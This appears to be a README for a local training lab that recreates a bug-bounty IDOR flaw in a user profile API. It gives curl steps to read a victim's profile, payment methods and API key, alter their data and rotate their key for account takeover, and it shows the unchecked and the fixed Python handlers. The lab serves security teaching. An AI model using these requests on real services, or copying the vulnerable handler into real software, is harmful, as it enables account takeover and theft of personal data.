# Lab #001 — IDOR on User Profile API

**Bounty:** $1,200  
**Vulnerability:** Insecure Direct Object Reference (IDOR) — missing ownership check  
**Severity:** High (CVSS 8.1) — Critical (9.1) with API key rotation  
**Source writeup:** https://hackingfordummies.com/articles/bb-writeup-idor-to-account-takeover/

---

## What happened

A hunter found that Acme Corp's user profile API verified authentication (is the token valid?)
but never checked authorisation (does this token belong to the user in the URL?).

Every endpoint that accepted a `user_id` path parameter was affected. The triage team
found 7 vulnerable endpoints during internal review. The API key endpoint was the most
critical — it allowed an attacker to rotate another user's API key and fully take over
their account.

The fix was deployed as middleware at the API gateway level 13 days after triage,
checking path parameters against the token's user claim before any handler runs.

---

## Setup

```bash
docker compose up --build
```

App runs at **http://localhost:5020**

---

## Your credentials

```
Attacker token: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
Attacker ID:    1
Victim ID:      2
```

---

## Attack path

### Step 1 — Confirm your own profile works
```bash
curl http://localhost:5020/api/v1/users/1/profile \
  -H "Authorization: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
```

### Step 2 — Read the victim's profile (IDOR)
```bash
curl http://localhost:5020/api/v1/users/2/profile \
  -H "Authorization: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
```

The flag is in the `internal_note` field of the victim's profile.

### Step 3 — Modify the victim's profile
```bash
curl -X PUT http://localhost:5020/api/v1/users/2/profile \
  -H "Authorization: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" \
  -H "Content-Type: application/json" \
  -d '{"name": "Pwned", "phone": "+1-000-0000", "address": "Hacked"}'
```

### Step 4 — Read victim's payment methods
```bash
curl http://localhost:5020/api/v1/users/2/payment-methods \
  -H "Authorization: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
```

### Step 5 — Read victim's live API key (critical)
```bash
curl http://localhost:5020/api/v1/users/2/api-keys \
  -H "Authorization: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
```

### Step 6 — Rotate the victim's API key (full ATO)
```bash
curl -X POST http://localhost:5020/api/v1/users/2/api-keys \
  -H "Authorization: Bearer attacker-token-aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" \
  -H "Content-Type: application/json" \
  -d '{"label": "Attacker Key"}'
```

The victim's original key is now invalid. Their integrations break. You own the account.

---

## All 7 vulnerable endpoints

| Method     | Endpoint                                        | Impact                        |
|------------|-------------------------------------------------|-------------------------------|
| GET        | /api/v1/users/{id}/profile                      | PII exposure + flag           |
| PUT        | /api/v1/users/{id}/profile                      | Modify victim's PII           |
| GET        | /api/v1/users/{id}/orders                       | Order history                 |
| GET        | /api/v1/users/{id}/payment-methods              | Card details                  |
| GET / POST | /api/v1/users/{id}/support-tickets              | Private conversations         |
| GET        | /api/v1/users/{id}/referral-code                | Steal referral code           |
| GET / PUT  | /api/v1/users/{id}/notification-settings        | Read/change preferences       |
| GET        | /api/v1/users/{id}/api-keys                     | Read live API key ⚠ CRITICAL  |
| POST       | /api/v1/users/{id}/api-keys                     | Rotate key → full ATO ⚠ CRITICAL |

---

## The fix

Authorization middleware that rejects any request where the `user_id` path parameter
does not match the authenticated user's ID from the token:

```python
# ✗ what the app was doing
@app.route("/api/v1/users/<int:uid>/profile")
@require_auth
def get_profile(uid):
    return db.query("SELECT * FROM users WHERE id = ?", uid)

# ✓ what it should do
@app.route("/api/v1/users/<int:uid>/profile")
@require_auth
def get_profile(uid):
    if g.token_user_id != uid:
        return {"error": "Forbidden"}, 403
    return db.query("SELECT * FROM users WHERE id = ?", uid)
```

---

## Safety

Run locally only. Do not expose to the internet.
